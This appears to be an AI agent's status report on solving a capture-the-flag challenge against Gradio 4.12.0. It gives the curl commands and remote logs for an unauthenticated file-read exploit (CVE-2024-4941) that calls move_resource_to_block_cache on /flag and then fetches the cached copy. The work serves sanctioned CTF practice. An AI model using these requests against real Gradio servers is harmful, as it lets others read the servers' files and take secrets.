# remote-lane-confirm (worker, gradio-old)

STATUS: OK — flag reproduced independently on a fresh remote instance and confirmed on our account.

WHAT I RAN:
```
cd ~/Documents/homodeus/ctf/yccyber-bspw-2026
docker images | grep gradio            # ctf-gradio-old:latest present (735MB, amd64) -> no rebuild needed
python3 scripts/ycc.py status gradio-old
# local verify against the pre-existing ctf-gradio-local container on :7860
curl -s http://127.0.0.1:7860/config | ... component ids [3,4,5,6,1,7,8,9,10,11,2,12,13,14]
curl -s -X POST http://127.0.0.1:7860/component_server -H 'content-type: application/json' \
  -d '{"session_hash":"aaaaaaaaaaa","component_id":3,"fn_name":"move_resource_to_block_cache","data":"/flag"}'
curl -s "http://127.0.0.1:7860/file=/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"
curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.1:7860/file=/flag"
# remote
./scripts/withinst.py gradio-old python3 .../challenges/gradio-old/work/remote_exploit.py
python3 scripts/ycc.py submit gradio-old 'flag{gradio_old_3a36023693}'
```
NOTE: `./scripts/withinst.py <cid> -- bash -c ...` (the form in briefs/COMMON.md) fails with
`FileNotFoundError: '--'` because withinst.py takes argv[2:] verbatim. Call it as
`./scripts/withinst.py <cid> <cmd> [args...]`, no `--`.

EVIDENCE:

Local (fake flag, LOCAL-ONLY):
1. POST /component_server -> 200 `"/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"`
2. GET /file=<that> -> 200, content-length 22, body `flag{local_test_flag}`
3. GET /file=/flag -> 403 (negative control holds)

Remote, fresh instance `gradio-old-de685e423013.challs.yccyber.club:80` (work/remote_run.log):
```
[0] GET /config -> 200 (6646 bytes)
[0] component ids: [3, 4, 5, 6, 1, 7, 8, 9, 10, 11, 2, 12, 13, 14]
[1] POST /component_server cid=3 -> 200 b'"/tmp/gradio/833231ac271aa8810885be85a48bbdd8f90ee4e8/flag"'
[2] GET /file=/tmp/gradio/833231ac271aa8810885be85a48bbdd8f90ee4e8/flag -> 200
flag{gradio_old_3a36023693}
[3] negative control GET /file=/flag -> 403 (expect 403)
FLAG flag{gradio_old_3a36023693}
```
Submit -> `409 badAlreadySolvedChallenge`. `/v1/users/me` shows the solve on account `homodeus`:
`gradio-old 605 pts 2026-11-28T11:27:34Z` (the remote lane had already landed it minutes earlier;
this run is an independent second confirmation from a different instance and cache path).

FINDING: Gradio 4.12.0 `/component_server` dispatches to any block method by name
(CVE-2024-4941). `move_resource_to_block_cache('/flag')` copies /flag into `/tmp/gradio/<sha>/`
and registers it in `temp_files`, so `/file=` serves it because `created_by_app` becomes true.
No auth, no session, one POST plus one GET.

NEXT: nothing to do; challenge solved and scored. Next free action for the swarm is another id.
